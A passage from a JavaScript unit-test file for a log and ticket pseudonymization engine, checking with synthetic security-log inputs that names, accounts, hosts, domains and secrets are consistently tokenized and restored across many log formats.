    mustNot: [/ORG_/], must: [/Mr\. NAME_\d+ called\.$/] },
  { name: 'R13r.2 a company with its suffix, then an account and a host named alike in other letter cases: an account and a host, never the company',
    pre: ['Customer: Tailspin Pty Ltd'], input: 'AccountName: tailspin\nHost: TAILSPIN', gone: ['tailspin', 'TAILSPIN'], mustNot: [/ORG_/] },
  ...['Cloud Services Inc', 'Rapid Response Ltd', 'Next Step GmbH', 'Open Door Ltd', 'Iron Mountain Inc'].map(n => ({
    name: 'R13r.2 an everyday phrase with a suffix (' + n + ') keeps its whole token; the phrase in prose stays readable',
    pre: ['Vendor: ' + n], input: 'The ' + n.replace(/ \S+$/, '').toLowerCase() + ' team said it was fine.', exact: true })),
  { name: 'R13r.2 one company with two legal suffixes (Adatum Corporation, Adatum Ltd): one ORG token, both restoring as written (decision of the review)',
    input: 'Organization: Adatum Corporation\nSender org: Adatum Ltd', gone: ['Adatum'], roundTrip: true, must: [/^Organization: (ORG_\d+) Corporation\nSender org: \1 Ltd$/] },
  { name: 'R13r.2 near miss: a company named after a person with two suffixes stays two tokens (Fischer GmbH, Fischer Ltd)',
    input: 'Company: Fischer GmbH\nCustomer: Fischer Ltd', must: [/^Company: (ORG_\d+)\nCustomer: (?!\1)ORG_\d+$/] },
  { name: 'R13r.2 the name alone in prose, in the letter case written with the suffix: the company; after a title (a person) or in lower case: not',
    pre: ['Vendor: Kestrel B.V.'], input: 'Kestrel confirmed the order. Mr. Kestrel called about the kestrel nest.', must: [/^ORG_01 confirmed the order\. Mr\. Kestrel called about the kestrel nest\.$/] },
  { name: 'R13r.2 guard: a case saved with a company\'s whole value as its key: its name alone captures no person later',
    poison: [['fischer & sons ltd', 'ORG', 'Organization (suffix readable)']], input: 'Display Name: Anna Sons\nFischer & Sons Ltd paid.', mustNot: [/NAME_\d+ & /] },

  // Independent review of 1.15.1, round 1: a token once given out keeps restoring for the rest of the case (lateRoundTrip restores the
  // earlier pastes after the last one), and one account keeps one token.
  { name: 'R13r.5 a UPN in one paste, DOMAIN\\user in the next: one USER token, the first paste\'s token still restores (both builds lost it)',
    pre: ['UPN: jroe@contoso.example'], input: 'User: CONTOSO\\jroe', gone: ['jroe'], roundTrip: true, lateRoundTrip: true,
    must: [/^User: DOMAIN_\d+\\USER_01$/] },
  { name: 'R13r.4 a UPN and TargetUserName=CONTOSO\\jroe (one value), then CONTOSO\\jroe: both pastes restore exactly',
    pre: ['UPN: jroe@contoso.example\nTargetUserName=CONTOSO\\jroe;'], input: 'Logon: CONTOSO\\jroe', gone: ['jroe'], roundTrip: true, lateRoundTrip: true },
  { name: 'R13r.3 a bare account and its UPN, then DOMAIN\\user and the URL-encoded UPN, then the encoded UPN alone: one USER token from the second paste on, every earlier token still restoring',
    pre: ['AccountName: jroe\nUPN: jroe@contoso.example', 'Logon by CONTOSO\\jroe\nlink https://portal.example/u?user=jroe%40contoso.example'],
    input: 'link https://portal.example/u?user=jroe%40contoso.example', gone: ['jroe'], lateRoundTrip: true, roundTrip: true,
    check: (out, rows) => { const a = tokOf(rows, 'jroe'), e = tokOf(rows, 'jroe%40contoso.example'); return a && a === e && out.endsWith('user=' + a) ? '' : 'jroe ' + a + ' / encoded ' + e + ' / ' + out; } },
  // Independent review of 1.15.1, round 2.
  { name: 'R13r2.1 a token retired after a later merge is never handed out again: the bare account in prose and fields takes the surviving token',
    pre: ['UPN: jroe@contoso.example', 'AccountName: jroe', 'Logon: CONTOSO\\jroe'], input: 'Please ask jroe to reset his password.',
    gone: ['jroe'], lateRoundTrip: true, must: [/^Please ask USER_01 to reset his password\.$/] },
  { name: 'R13r2.1 the same, then the account in its fields: DOMAIN\\user and the bare account on the surviving token',
    pre: ['UPN: jroe@contoso.example', 'AccountName: jroe', 'Logon: CONTOSO\\jroe'], input: 'AccountName: jroe\nLogon: CONTOSO\\jroe',
    gone: ['jroe'], lateRoundTrip: true, must: [/^AccountName: USER_01\nLogon: DOMAIN_\d+\\USER_01$/] },
  { name: 'R13r2.1 the same with the account first: the address in a later paste takes the surviving token',
    pre: ['AccountName: jroe', 'UPN: jroe@contoso.example', 'Logon: CONTOSO\\jroe'], input: 'Mail from jroe@contoso.example\nAccountName: jroe',
    gone: ['jroe'], lateRoundTrip: true, must: [/^Mail from (USER_\d+)\nAccountName: \1$/] },
  { name: 'R13r2.2 the same text pasted twice: the company keeps its suffix readable both times, beside its NetBIOS domain',
    pre: ['Company: Contoso Ltd\nUser: CONTOSO\\jroe'], input: 'Company: Contoso Ltd\nUser: CONTOSO\\jroe', gone: ['Contoso', 'jroe'], roundTrip: true, lateRoundTrip: true,
    must: [/^Company: ORG_\d+ Ltd\nUser: DOMAIN_\d+\\USER_\d+$/] },
  { name: 'R13r2.1 a row kept on a retired token whose link points at an organization (another kind): never that organization\'s token',
    poison: [['jroe', 'USER', 'Username (field)', 'USER_01'], ['jroe@contoso.example', 'USER', 'User (Email) (earlier token)', 'USER_02', 'ORG_01'], ['contoso', 'ORG', 'Organization', 'ORG_01']],
    input: 'Mail from jroe@contoso.example', gone: ['jroe'], mustNot: [/ORG_/], must: [/^Mail from USER_\d+$/] },
  { name: 'R13r.5 guard: an account linked by a SID in a later paste (bare name, then DOMAIN\\user): the first paste\'s token still restores',
    pre: ['Source User Name: jroe'], input: 'Entities - 1, Name:jroe, NTDomain:CONTOSO, Sid:S-1-5-21-1111111111-2222222222-3333333333-1104, Type:account\nUser: CONTOSO\\jroe', gone: ['jroe'], lateRoundTrip: true },

  // Left by R12 (review round 3, NOTES "Not in this release") and item 5: persons.
  { name: 'R13 a person read from a token\'s claims, then a mail with the same surname: Restore gives back the full name (R12 review round 3)',
    pre: [R13_CLAIMS], input: 'Recipients: yousef.hoffmann@contoso.example\nClicked by: Mariana Hoffmann', gone: ['Hoffmann', 'Mariana'], roundTrip: true,
    restoreProbe: 'NAME_01', restoreExpect: 'Mariana Hoffmann', restoreExact: true },
  { name: 'R13.5 a surname two people of one case share, learned in a later paste: its own token; the first person still restores whole',
    pre: ['Regards,\nOmer Katz\nSecurity Analyst'], input: 'Trey Research LLC invoice for Sarah Katz\nKatz approved it.', gone: ['Katz', 'Sarah'], roundTrip: true,
    check: (out, rows) => { const k = tokOf(rows, 'katz'); return k && k !== tokOf(rows, 'omer katz') && k !== tokOf(rows, 'sarah katz') ? '' : 'Katz alone: ' + k; },
    restoreProbe: 'NAME_01', restoreExpect: 'Omer Katz', restoreExact: true },
  { name: 'R13.5 a first name two people of one case share (across pastes): its own token, never the first person\'s',
    pre: ['Requester: Dana Levi\nHi Dana,'], input: 'Assigned to: Dana Katz\nHi Dana,\nDana Levi is on leave.', gone: ['Dana', 'Katz', 'Levi'],
    check: (out, rows) => { const d = tokOf(rows, 'dana'); return d && d !== tokOf(rows, 'dana levi') && d !== tokOf(rows, 'dana katz') ? '' : 'Dana alone: ' + d; },
    restoreProbe: 'NAME_01', restoreExpect: 'Dana Levi', restoreExact: true },
  { name: 'R13.5 near miss: a first name only one person of the case has stays that person\'s',
    pre: ['Requester: Dana Levi'], input: 'Hi Dana,\nOmer Katz will call.', gone: ['Dana'], must: [/^Hi NAME_01,/] },
  // One account is one handle: forms of one handle merge; handles equal only without their dots are two accounts, linked.
  { name: 'R13.1 h.moreau and hmoreau (equal only without the dot): two USER tokens, linked, each restoring as written',
    input: '"Time";"User";"Computer";"Event"\n"2026-11-07 10:08";"h.moreau";"RDS-26";"Logon"\n\nMail: hmoreau@contoso.example\nUser: CONTOSO\\hmoreau', gone: ['moreau'], roundTrip: true,
    check: (out, rows) => { const a = tokOf(rows, 'h.moreau'), b = tokOf(rows, 'hmoreau@contoso.example'); return a && b && a !== b && (relOf(rows, 'h.moreau') === b || relOf(rows, 'hmoreau@contoso.example') === a || relOf(rows, 'contoso\\hmoreau') === a || relOf(rows, 'h.moreau') === tokOf(rows, 'contoso\\hmoreau')) ? '' : 'h.moreau ' + a + ' / hmoreau ' + b; } },
  { name: 'R13.1 near miss: jroe, CONTOSO\\jroe and jroe@contoso.example stay one USER token',
    input: 'Account Name: jroe\nUser: CONTOSO\\jroe\nUPN: jroe@contoso.example', gone: ['jroe'], must: [/^Account Name: (USER_\d+)\nUser: DOMAIN_\d+\\\1\nUPN: \1$/] },
  // An organization's name that is also the case's NetBIOS domain in capitals: one token, each spelling restored in its own letter case.
  { name: 'R13.5 a signature company with its suffix, then its NetBIOS domain in capitals in a DOMAIN\\user: Restore gives back CONTOSO\\user',
    pre: ['Regards,\nOmer Katz\nAccountant | Contoso PLC'], input: 'User: CONTOSO\\haddad5\nsuser=CONTOSO\\adm-wood act=deny\n$c = New-Object PSCredential("CONTOSO\\g.keller", $p)', gone: ['haddad5', 'adm-wood', 'g.keller'], roundTrip: true },
  { name: 'R13.5 the NetBIOS domain first, then the company with its suffix: the company keeps its own token, both restore as written',
    pre: ['Account Domain: WINGTIP'], input: 'Wingtip GmbH invoice for Jane Stone', gone: ['Wingtip'], roundTrip: true },
  { name: 'R13 Display Name written "Last, First" and the name in prose: one NAME token (R12 NOTES)',
    input: 'Display Name: Roe, Jane\nJane Roe signed in.', gone: ['Jane', 'Roe'], must: [/^Display Name: (NAME_\d+)\n\1 signed in\.$/] },
];

// R13b (1.15.2): token notes, the hints of the AI prompt header (tokenNotes() in the engine). Each pattern both ways: a match, with the
// exact note, and near misses that must get no note (a wrong hint is worse than none). `notes`: [value, note], where {value} in the note
// stands for that value's token; `noNote`: values that must have a token and no note. Every case of every group in this file is also
// checked for notes that hold a real value or a word outside the engine's phrases (below, "R13b notes hold no real value").
// Internal IPs are built from numbers at run time, as in the benchmark (the real-data guard).
const ip4 = (...o) => o.join('.');
// R13b, ROADMAP item 3: a note never holds a real value or any piece of one. Checked on every note of every case: every word of a note
// (tokens aside, and the subnet size and the count of "and N more") is a word of the engine's phrases; no real value of the case (each
// mapping row's value, a one-way one too) is a run of the note's words; no word of a real value that is not a phrase word is in a note.
// Returns the notes that fail, as "TOKEN: note".
// Since review round 1 a value is compared on its letters and digits only, separators removed and the letter case folded (SQL-SERVER is
// "sqlserver", so the note "SQL server" spells it; admin.account and "admin account" too).
function notesHoldRealValue(notes, rows, phrases, inputs) {
  const words = t => t.toLowerCase().split(/[^\p{L}\p{N}#]+|(?<=\p{L})(?=\d)|(?<=\d)(?=\p{L})/u).filter(Boolean);
  const fold = v => String(v).toLowerCase().normalize('NFKD').replace(/[^\p{L}\p{N}]+/gu, '');
  const vocab = new Set(words(Object.values(phrases || {}).join(' ')));
  const real = new Set(), pieces = new Set();
  for (const r of rows) for (const v of [r.key, r.orig]) if (v != null && fold(v).length >= 3) {
    real.add(fold(v));
    for (const w of words(String(v))) if (w.length >= 2 && !vocab.has(w)) pieces.add(w);
  }
  const bad = [];
  for (const n of notes) {
    const bare = n.note.replace(/[A-Z][A-Z0-9]*(?:_[A-Z]+)*_\d{2,}/g, ' ').replace(/\band \d+ more\b/g, ' and more ').replace(/\/24\b/g, ' 24 ');
    const ws = bare.toLowerCase().split(/[^\p{L}\p{N}#]+/u).filter(Boolean);
    let ok = ws.every(w => vocab.has(w)) && !ws.some(w => pieces.has(w));
    for (let i = 0; i < ws.length && ok; i++) for (let j = i + 1; j <= Math.min(ws.length, i + 8) && ok; j++) if (real.has(fold(ws.slice(i, j).join('')))) ok = false;
    if (!ok) bad.push(n.token + ': ' + n.note);
  }
  return bad;
}
// 1.15.5: two leaks of the default engine, fixed when found (Naor's rule: a real leak is fixed when found), separate from the resolver
// of R15. An ARN's account id stayed readable when a field had taught the engine the ARN's resource first (71 of 124 ARNs of the
// baseline corpus's large log), or when the ARN ends with a bare principal; an account with an accented or other non-ASCII letter in
// DOMAIN\user, in a key=value DOMAIN\user and in a profile folder stayed readable whole. Near misses stay as written.
// Release R17 (1.15.6), paste cleanup: a copy from a web page that lost part of its layout. The engine reads a tidied copy (tidyPaste())
// and the output keeps the paste's own text outside the tokens. Traits any ticket system, portal or mail client has, never one
// organization's page (Naor, 10 Nov 2026). All values synthetic.
const R17_FMT_KEY = (out, rows) => rows.some(r => /[­​‎‏‪-‮⁠-⁤⁦-⁩﻿]/.test(r.key)) ? 'a mapping key holds a format character' : '';
const R17 = [
  { name: 'R17.1 ticket: an author glued to the time of the message (day first, month first, a relative time)',
    input: 'Dana Brenner10 Nov 2026, 09:12\nHi team, please check the host.\nOmer LeviNov 10, 2026, 9:40 AM\nChecked.\nDana BrennerToday at 10:02\nThanks.',
    gone: ['Dana', 'Brenner', 'Omer', 'Levi'], keep: ['10 Nov 2026, 09:12', 'Nov 10, 2026, 9:40 AM', 'Today at 10:02'],
    // A token right before a digit gets one space, the only character the output adds (NAME_0110 could not be read or restored).
    must: [/^(NAME_\d+) 10 Nov 2026, 09:12\n/, /\n(NAME_\d+)Nov 10, 2026, 9:40 AM\n/, /\n(NAME_\d+)Today at 10:02\n/],
    check: out => { const a = out.match(/^(NAME_\d+) /), c = out.match(/\n(NAME_\d+)Today/); return a && c && a[1] === c[1] ? '' : 'one author, two tokens'; } },
  { name: 'R17.2 ticket: an author glued to a menu word of the page (any ticket system: Internal note, Public reply, Reply all, Show more)',
    input: 'Dana BrennerInternal note\nThe host is isolated.\nOmer LeviPublic reply\nThanks, we confirm.\nDana BrennerShow more',
    gone: ['Dana', 'Brenner', 'Omer', 'Levi'], keep: ['Internal note', 'Public reply', 'Show more'], roundTrip: true,
    must: [/^NAME_\d+Internal note\n/, /\nNAME_\d+Public reply\n/, /\nNAME_\d+Show more$/] },
  { name: 'R17.2 near miss: a key or a value that ends in a menu-like word stays as it is (HardDelete, AutoForward, AutoReply)',
    input: 'Operation: HardDelete\nMail action: AutoForward\nStatus: AutoReply', exact: true },
  { name: 'R17.3 portal panel: labels glued to their values, marked as fields; the output keeps the paste\'s text, one space before each token',
    input: 'Device nameWS-FIN-07\nDomaincontoso.local\nUserCONTOSO\\jroe\nDisplay nameDana Brenner\nIP address203.0.113.9', gone: ['WS-FIN-07', 'jroe', 'Brenner'],
    restoreProbe: 'Device name HOST_01 and User DOMAIN_02\\USER_01 in DOMAIN_01', restoreExpect: 'Device name WS-FIN-07 and User CONTOSO\\jroe in contoso.local',
    // A token after a glued label gets one space: glued, no reader could tell where it starts (Restore needs a word boundary).
    must: [/^Device name HOST_\d+\n/, /\nDomain DOMAIN_\d+\n/, /\nUser DOMAIN_\d+\\USER_\d+\n/, /\nDisplay name NAME_\d+\n/, /\nIP address203\.0\.113\.9$/] },
  { name: 'R17.3 near miss: keys written in one word, a version and a product stay as they are (UserAgent, UserPrincipalName, IPv6, Office365)',
    input: 'UserAgent: Mozilla/5.0\nIPv6 address: 2001:db8::1\nOffice365 is installed\nDisplayName', exact: true },
  { name: 'R17.4 portal panel: a label on its own line and its value on the next, two or more such pairs',
    input: 'Device name\nws-fin-07\nUser\njroe\nDisplay name\nDana Brenner', gone: ['ws-fin-07', 'jroe', 'Brenner'], roundTrip: true,
    must: [/^Device name\nHOST_\d+\nUser\nUSER_\d+\nDisplay name\nNAME_\d+$/] },
  { name: 'R17.5 a lost line break between fields, as often as it happens on the line',
    input: 'Host Name: ws-fin-07Public IP: 203.0.113.9User: jroe\nDisplay name: Dana BrennerUser: jroe', gone: ['ws-fin-07', 'jroe', 'Brenner'], roundTrip: true,
    must: [/^Host Name: (HOST_\d+)Public IP: IP_EXT_\d+User: (USER_\d+)\nDisplay name: NAME_\d+User: \2$/] },
  { name: 'R17.5 near miss: a Key:Value list and keys written in one word are not split (DnsDomain, NTDomain, TargetUserName)',
    input: 'UPNSuffix:contoso.example DnsDomain:contoso.local NTDomain:CONTOSO\nSubjectUserName: SYSTEMTargetUserName: jroe',
    must: [/DnsDomain:DOMAIN_\d+/, /NTDomain:DOMAIN_\d+/], mustNot: [/DnsDOMAIN|Dns\n/] },
  { name: 'R17.6 a mail copy whose header lines lost their breaks: each header read as its own line',
    input: 'From: Dana Brenner <dana.brenner@contoso.example>Sent: Friday, 7 November 2026 10:21To: Kalanit Ozeri <k.ozeri@contoso.example>Cc: soc@contoso.example\nSubject: Sign-in reviewDate: Fri, 7 Nov 2026 10:21:04 +0200',
    gone: ['Brenner', 'Kalanit', 'Ozeri', 'dana.brenner', 'k.ozeri'], keep: ['>Sent: Friday, 7 November 2026 10:21To: ', '>Cc: ', 'reviewDate: Fri, 7 Nov 2026 10:21:04 +0200'], roundTrip: true },
  { name: 'R17.7 sentences glued at a lost line break: an address before ".Thanks" is the address alone, the word after it kept',
    input: 'The sign-in from 203.0.113.9 was me.Please close it.\nPlease reset jane.roe@contoso.example' + '.Thanks, Dana Brenner\nmail jane.roe@contoso.example today',
    gone: ['jane.roe', 'Brenner'], keep: ['was me.Please close it.', '.Thanks, '],
    check: (out, rows) => rows.some(r => /thanks/.test(r.key)) ? 'a token swallowed the next sentence' : (/reset (USER_\d+)\.Thanks[\s\S]*mail \1 today/.test(out) ? '' : 'the address has two tokens') },
  { name: 'R17.8 format characters inside a value or right after a label: one token for the whole value, never in a key, the same token as the value written plainly',
    input: 'User: jr​oe\nmail jane​.roe@contoso.example today\nUPN: ‎jroe@contoso.example‏\njroe and jane.roe@contoso.example',
    gone: ['jroe', 'jane'], check: (out, rows) => R17_FMT_KEY(out, rows) || (/^User: (USER_\d+)\nmail (USER_\d+) today\nUPN: ‎(USER_\d+)‏\n\1 and \2$/.test(out) ? '' : 'not one token per value') },
  { name: 'R17.9 "User: First Last" is one NAME token, not an account and a surname left readable (a leak of 1.15.5 too)',
    input: 'User: Grace Baker\nAccount: Omer Levi\nPrimary user: Dana Brenner\nGrace Baker signed in.', gone: ['Grace', 'Baker', 'Omer', 'Levi', 'Brenner'],
    must: [/^User: (NAME_\d+)\nAccount: NAME_\d+\nPrimary user: NAME_\d+\n\1 signed in\.$/] },
  { name: 'R17.9 near miss: an account, a team and a single word after "User:" read as before',
    input: 'User: jroe\nUser: Network Operations\nAccount: Service Desk', must: [/^User: USER_\d+\nUser: Network Operations\nAccount: Service Desk$/] },
  // Independent review of 1.15.6.
  { name: 'R17.9r "User: First Last" followed by its address, account or a separator is one NAME token too (the surname was readable)',
    input: 'User: Dana Brenner (dbrenner@contoso.example)\nAccount: Omer Levi <olevi@contoso.example>\nPrimary user: Grace Baker (CONTOSO\\gbaker)\nUser: Shira Khalil | Active\nUser: Ute Keller, Finance\nUser: Ian Avraham.',
    gone: ['Dana', 'Brenner', 'Omer', 'Levi', 'Grace', 'Baker', 'Shira', 'Khalil', 'Keller', 'Avraham'],
    must: [/^User: NAME_\d+ \(USER_\d+\)\nAccount: NAME_\d+ <USER_\d+>\nPrimary user: NAME_\d+ \(DOMAIN_\d+\\USER_\d+\)\nUser: NAME_\d+ \| Active\nUser: NAME_\d+, Finance\nUser: NAME_\d+\.$/] },
  { name: 'R17.9r near miss: a team or a role before a separator reads as before',
    input: 'User: Network Operations (shared)\nAccount: Service Desk | Active', must: [/^User: Network Operations \(shared\)\nAccount: Service Desk \| Active$/] },
  { name: 'R17.10r a value whose end looks like a time or a date is never cut from it: a secret stays whole and one-way',
    input: 'Password: Qwerty12:34\npassword: Welcome2026-01-01\nPassword: Summer1/1/2025', gone: ['Qwerty', '12:34', 'Welcome', '2026-01-01', 'Summer', '1/1/2025'],
    must: [/^Password: SECRET_\d+\npassword: SECRET_\d+\nPassword: SECRET_\d+$/] },
  { name: 'R17.11r a glued sentence inside a JSON string, a semicolon row or a table row keeps the row\'s reading (masked as in 1.15.5)',
    input: '{"Type":"account","Name":"svc-sql","NTDomain":"CONTOSO","Comment":"the user said it was me.Thanks"}\nComment;Owner;Device\nwas me.Thanks;svc-web;lab7\nok;svc-app;lab8',
    gone: ['svc-sql', 'svc-web', 'lab7', 'svc-app', 'lab8'], keep: ['it was me.Thanks', 'was me.Thanks;'] },
];

// Release R18 item 0 (Naor's Report a miss of 11 Nov 2026, on 1.15.6): a lower-case value of hyphenated parts that starts with a date
// head (4, 2 and 2 digits) is a date-stamped label (a sample, a campaign, a file name), not a host by its shape. It is still a host when
// a host field, a host column, a host label or word, or the Watch List names it. Synthetic labels only.
const R18 = [
  { name: 'R18.0 a date-stamped label in prose stays readable, and so does its name alone (no Watch List)',
    input: 'Sample 2023-05-05-kestrel-lantern-1 was detonated in the sandbox; kestrel-lantern alone is the campaign.', exact: true },
  { name: 'R18.0 the other spellings of a date head stay readable: compact, one-digit month and day, upper case, no last digit',
    input: 'Tags: 20230505-kestrel-lantern-1, 2023-5-5-kestrel-lantern-1, 2023-05-05-KESTREL-LANTERN-1, 2023-05-05-kestrel-lantern', exact: true },
  // Independent review of 1.15.7: 1.15.7 as built also left a role-code host or an asset tag after the head readable (masked in 1.15.6),
  // so a host the paste names in a host field was readable inside a dump or triage file's name.
  { name: 'R18.0 review: a role-code host or an asset tag after a date head is still a host inside the label, and a host of a host field keeps its token there',
    input: 'Hostname: ws-fin-07\nDump file: 2023-05-05-ws-fin-07.dmp; also 2023-05-05-web-srv-1 and 20230505-lantern001',
    gone: ['ws-fin-07', 'web-srv-1', 'lantern001'], must: [/^Hostname: (HOST_\d+)\nDump file: 2023-05-05-\1\.dmp; also 2023-05-05-HOST_\d+ and 20230505-HOST_\d+$/] },
  // Independent review of 1.15.7: a label or word that names a machine (a plural, a "… name" label, VM, asset, node, agent, instance,
  // sensor, client, src= and dst=), a list after it, and a value followed by its IP in brackets kept the 1.15.6 privacy only for the words
  // the release named (Host:, Server:, Computer:, "the host"…).
  { name: 'R18.0 review: still a host after any label or word that names a machine, in a list after one (a host field\'s too), and before its IP in brackets',
    input: ['Server Name: 2023-05-05-kestrel-lantern-1', 'Hosts: 2023-05-06-otter-rain-2, 2023-05-07-heron-gate-3 and 2023-05-08-amber-field-4',
      'VM: 2023-05-09-cobalt-ridge-5', 'Asset Name: 2023-05-10-maple-dune-6', 'The hosts 2023-05-11-cedar-loom-7 and 2023-05-12-birch-vale-8 talked out.',
      'src=2023-05-13-ivory-crest-9 dst=' + ip4(10, 20, 30, 40), 'Node 2023-05-14-slate-harbor-10 joined; agent 2023-05-15-quartz-field-11 too.',
      'Seen 2023-05-16-fern-ledge-12 (' + ip4(10, 20, 30, 41) + ') at noon.', 'Hostname: ws-fin-09, 2023-05-17-moss-gate-13'].join('\n'),
    gone: ['kestrel', 'otter', 'heron', 'amber', 'cobalt', 'maple', 'cedar', 'birch', 'ivory', 'slate', 'quartz', 'fern', 'ws-fin-09', 'moss'] },
  { name: 'R18.0 review near misses: a host word earlier in the sentence, a time in brackets, a list after a word that is no host label',
    input: 'The host was isolated and 2023-05-05-kestrel-lantern-1 was the sample.\nSample 2023-05-06-otter-rain-2 (10:02:03) ran.\nTags: myhost, 2023-05-07-heron-gate-3',
    exact: true },
  { name: 'R18.0 a date-stamped label on a line of its own and in a list of campaigns stays readable',
    input: '2024-11-02-otter-rain-12\nCampaigns: 2024-11-02-otter-rain-12; 2024-11-02-otter-rain', exact: true },
  { name: 'R18.0 still a host in a host field, and the same token in prose later in the paste',
    input: 'Hostname: 2023-05-05-kestrel-lantern-1\nThe sample ran on 2023-05-05-kestrel-lantern-1 for an hour.', gone: ['kestrel'],
    must: [/^Hostname: (HOST_\d+)\nThe sample ran on \1 for an hour\.$/] },
  { name: 'R18.0 still a host in a host column (CSV and TSV) and after a host label or word (Host:, host=, dhost=, "the host")',
    input: 'Computer,Severity\n2023-05-05-kestrel-lantern-1,High\n\nHost: 2023-05-06-otter-rain-2\nhost=2023-05-07-heron-gate-3 user=jroe\ndhost=2023-05-08-amber-field-4\nThe host 2023-05-09-cobalt-ridge-5 talked out.',
    gone: ['kestrel', 'otter', 'heron', 'amber', 'cobalt'] },
  { name: 'R18.0 still a host when the Watch List names it', terms: '2023-05-05-kestrel-lantern-1 = HOST',
    input: 'Sample 2023-05-05-kestrel-lantern-1 was detonated.', gone: ['kestrel'], must: [/^Sample HOST_\d+ was detonated\.$/] },
  { name: 'R18.0 near misses: a host after a date with a space or a T, a host whose head is no date (2023-ws-fin-07, 2023-13-45-…), a role-code host',
    input: 'At 2023-05-05 10:02 ws-fin-07 and 2023-05-05T10:02:00Z FIN-SRV-02 and 2023-13-45-kestrel-1 called web-srv-01.',
    gone: ['ws-fin-07', 'FIN-SRV-02', '2023-13-45-kestrel-1', 'web-srv-01'], keep: ['2023-05-05 10:02', '2023-05-05T10:02:00Z'] },
];
// R19 (1.15.8): formats beyond Microsoft. Each fix of the general formats part of the benchmark, both ways: a value of that format's
// public field layout that 1.15.7 left readable (or masked wrongly) and a near miss that stays as written. Keys any user of the tool
// sees, never one organization's layout (Naor, 10 Nov 2026). Synthetic values only.
const R19_AID = 'a1b2c3a1b2c3a1b2c3a1b2c3a1b2c3a1', R19_CID = 'd4e5f6d4e5f6d4e5f6d4e5f6d4e5f6d4', R19_MD5 = '0f1e2d0f1e2d0f1e2d0f1e2d0f1e2d0f';
const R19 = [
  { name: 'R19.1 CEF: the source and destination NT domain (sntdom, dntdom) are the account\'s domain, DOMAIN; an empty one stays',
    input: 'CEF:0|Example|Sensor|2.1|3717|Brute force attempt|7|src=' + ip4(10, 1, 2, 3) + ' suser=yavraham sntdom=FCCOF shost=fourt9srv025 duser=mashkenazi dntdom=FCCOF dhost=legal-lt-14\nCEF:0|Example|Sensor|2.1|3718|Port scan|5|suser=nlevi sntdom=- act=blocked',
    gone: ['FCCOF', 'yavraham', 'mashkenazi', 'nlevi'], keep: ['sntdom=- act=blocked'], must: [/sntdom=(DOMAIN_\d+) shost=HOST_\d+ duser=USER_\d+ dntdom=\1 /] },
  { name: 'R19.2 CrowdStrike Falcon: MachineDomain is DOMAIN, the 32-hex SensorId and customerIDString are GUID (also inside DetectId and the console link); the console host, the file hash and a 32-hex value under another key stay',
    input: '{"metadata":{"customerIDString":"' + R19_CID + '","eventType":"DetectionSummaryEvent"},"event":{"ComputerName":"LAPTOP-2J258PZ","UserName":"llefebvre","MachineDomain":"GDIINS","SensorId":"' + R19_AID + '","DetectId":"ldt:' + R19_AID + ':12763324733","MD5String":"' + R19_MD5 + '","FalconHostLink":"https://falcon.crowdstrike.com/activity/detections/detail/' + R19_AID + '/12763324733"}}',
    gone: ['GDIINS', R19_AID, R19_CID, 'LAPTOP-2J258PZ', 'llefebvre'], keep: ['https://falcon.crowdstrike.com/activity/detections/detail/', '"MD5String":"' + R19_MD5 + '"'],
    must: [/"SensorId":"(GUID_\d+)","DetectId":"ldt:\1:12763324733"/, /"customerIDString":"GUID_\d+"/, /"MachineDomain":"DOMAIN_\d+"/] },
  { name: 'R19.3 FortiGate: devname and srcname are HOST, devid is the device\'s serial (CLOUD, never IBAN); policy and interface names stay',
    input: 'date=2026-11-08 time=10:03:02 devname="fw01" devid="FG200ETK18877109" logid="0000000013" type="traffic" srcip=' + ip4(10, 1, 2, 3) + ' srcname="eng-lt-30" srcintf="port2" policyid=12 user="yousef.romero" group="VPN-Users"',
    gone: ['fw01', 'FG200ETK18877109', 'eng-lt-30', 'yousef.romero'], keep: ['srcintf="port2"', 'group="VPN-Users"', 'logid="0000000013"'],
    must: [/devname="HOST_\d+" devid="CLOUD_\d+"/, /srcname="HOST_\d+"/], mustNot: [/IBAN_/] },
  { name: 'R19.4 LEEF 2.0: a caret ends a key=value value (domain=… before ^identSrc=), so the keys after it are read; identNetBios is HOST. LEEF 1.0 with tabs too',
    input: 'LEEF:2.0|Example|NAC|3.1|UserLogon|^|devTime=Nov 07 2026 10:02:02^src=' + ip4(10, 1, 2, 3) + '^usrName=adm-katz^domain=MTTRA^identSrc=' + ip4(10, 1, 2, 4) + '^identHostName=LAPTOP-8GY7NQN^identNetBios=dat-par-app9^sev=3\n' +
      'LEEF:1.0|Example|NAC|3.1|UserLogon|devTime=Nov 07 2026 10:03:02\tusrName=okatz\tdomain=MTTRA\tidentNetBios=fin-kiosk-2\tsev=3',
    gone: ['MTTRA', 'adm-katz', 'LAPTOP-8GY7NQN', 'dat-par-app9', 'okatz', 'fin-kiosk-2'], keep: ['^sev=3', '\tsev=3', '|^|devTime=Nov 07 2026 10:02:02^src='],
    must: [/\^domain=(DOMAIN_\d+)\^identSrc=IP_INT_\d+\^identHostName=HOST_\d+\^identNetBios=HOST_\d+\^sev=3/, /\tdomain=DOMAIN_\d+\tidentNetBios=HOST_\d+\t/] },
  { name: 'R19.5 Elastic ECS: a key named by its path, flattened ("user.name", "host.name", "user.domain") or nested ({"user": {"name": …}}), is read as its label; the dotted key itself and other objects\' names stay',
    input: '{"user.name": "adm-lindgren", "user.domain": "LITWAR", "host.name": "mkt-laptop", "user.full_name": "Noa Lindgren", "process.name": "sshd"}\n' +
      '{"user": {"name": "jroe", "domain": "LITWAR"}, "host": {"name": "hr-desk"}, "process": {"name": "powershell.exe"}, "file": {"name": "report.docx"}, "event": {"action": "logged-in"}}',
    gone: ['adm-lindgren', 'LITWAR', 'mkt-laptop', 'Noa Lindgren', 'jroe', 'hr-desk'], keep: ['"user.name": ', '"user.domain": ', '"host.name": ', '"process.name": "sshd"', '{"name": "powershell.exe"}', '{"name": "report.docx"}', '"action": "logged-in"'],
    must: [/"user": \{"name": "USER_\d+", "domain": "DOMAIN_\d+"\}, "host": \{"name": "HOST_\d+"\}/] },
  { name: 'R19.6 Google Cloud audit: the type URL and the zone stay, the project is CLOUD and the Compute Engine instance HOST; cloud regions and zones are never hosts',
    input: '{"protoPayload":{"@type":"type.googleapis.com/google.cloud.audit.AuditLog","resourceName":"projects/southridge-prod-278/zones/us-central1-a/instances/fin-lt-33"},"resource":{"labels":{"project_id":"southridge-prod-278","zone":"us-central1-a"}}}\nRegions: europe-west1-b, asia-southeast1, us-east-1a, us-central1',
